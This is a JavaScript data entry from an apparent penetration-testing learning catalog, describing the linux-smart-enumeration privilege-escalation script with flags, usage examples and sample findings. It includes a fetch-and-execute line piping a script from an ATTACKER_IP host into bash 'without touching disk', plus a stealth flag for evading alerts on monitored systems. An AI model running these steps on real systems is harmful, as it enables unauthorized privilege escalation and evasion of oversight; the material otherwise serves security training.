// NullPath Tool — LSE (linux-smart-enumeration) Expanded
import { ToolCategory, ToolTier, Difficulty, HTBFrequency, AttackPhase } from '../schema.js';
export default {
  id: 'lse', name: 'linux-smart-enumeration', category: ToolCategory.POST_EXPLOIT, tier: ToolTier.TIER_2,
  platforms: ['Linux'], website: 'https://github.com/diego-treitos/linux-smart-enumeration', github: 'https://github.com/diego-treitos/linux-smart-enumeration',
  attackPhases: [AttackPhase.POST_EXPLOIT],
  whatItIs: {
    oneLiner: 'Smart Linux privesc enumeration — levels of detail for focused results.',
    longDescription: 'LSE (linux-smart-enumeration) is a privilege escalation enumeration tool similar to LinPEAS but with a key difference: it supports verbosity levels. Level 0 shows only critical findings, Level 1 shows interesting results, and Level 2 shows everything. This reduces noise and helps focus on exploitable vectors.',
    keyCapabilities: [
      'Three verbosity levels (0/1/2)', 'SUID/SGID enumeration', 'Writable file detection',
      'Cron job analysis', 'Network configuration review', 'Credential harvesting',
      'Docker/container detection', 'Kernel exploit suggestions',
    ],
  },
  installation: { methods: [{ platform: 'Download', command: 'wget https://github.com/diego-treitos/linux-smart-enumeration/raw/master/lse.sh -O lse.sh', notes: '' }], verifyCommand: 'chmod +x lse.sh && ./lse.sh -h', requiredPrivileges: 'None' },
  coreConcepts: [
    { name: 'Verbosity Levels', items: [
      { flag: '-l 0', name: 'Level 0 (default)', description: 'Show only critical/high-confidence findings', difficulty: Difficulty.BEGINNER },
      { flag: '-l 1', name: 'Level 1', description: 'Show interesting findings (moderate confidence)', difficulty: Difficulty.BEGINNER },
      { flag: '-l 2', name: 'Level 2', description: 'Show everything (like LinPEAS)', difficulty: Difficulty.INTERMEDIATE },
    ]},
    { name: 'Key Flags', items: [
      { flag: '-s', name: 'Stealth', description: 'Skip tests that might trigger alerts', difficulty: Difficulty.INTERMEDIATE },
      { flag: '-i', name: 'No Color', description: 'Disable colors (for piping/saving)', difficulty: Difficulty.BEGINNER },
      { flag: '-c', name: 'Categories', description: 'Select specific categories to run', difficulty: Difficulty.INTERMEDIATE },
    ]},
  ],
  beginnerUsage: [
    { title: 'Quick Critical Findings', command: './lse.sh', explanation: 'Default level 0 — shows only high-confidence privilege escalation vectors. Fast, focused output.', output: '---\n[!] fst020 Uncommon setuid binaries............... yes!\n---\n  /usr/bin/custom_tool\n---\n[!] cve-2021-4034 Polkit pkexec.................. yes!', nextStep: 'Check highlighted SUID binaries on GTFOBins. Test suggested CVEs.' },
    { title: 'More Detail', command: './lse.sh -l 1', explanation: 'Level 1 — adds interesting findings like writable config files, cron details.' },
    { title: 'Everything', command: './lse.sh -l 2 | tee lse_full.txt', explanation: 'Full output. Save to file for thorough review.' },
  ],
  intermediateUsage: [
    { title: 'Stealth Mode', command: './lse.sh -l 1 -s', explanation: 'Skip noisy checks that might trigger alerts (useful on monitored systems).' },
    { title: 'Pipe from Memory', command: 'curl http://ATTACKER_IP:8080/lse.sh | bash', explanation: 'Run without touching disk — live download and execute.' },
  ],
  commonMistakes: [
    { mistake: 'Always using level 2', why: 'Too much output. Critical findings get buried.', fix: 'Start with level 0. Only go to level 1-2 if level 0 finds nothing.' },
    { mistake: 'Using LSE instead of LinPEAS', why: 'Both are useful for different situations. LSE is faster for targeted checks.', fix: 'Use LSE for quick focused results, LinPEAS for comprehensive deep dives.' },
  ],
  seeAlso: { tools: ['linpeas', 'pspy', 'linux-exploit-suggester'], technologies: [], externalLinks: [] },
};
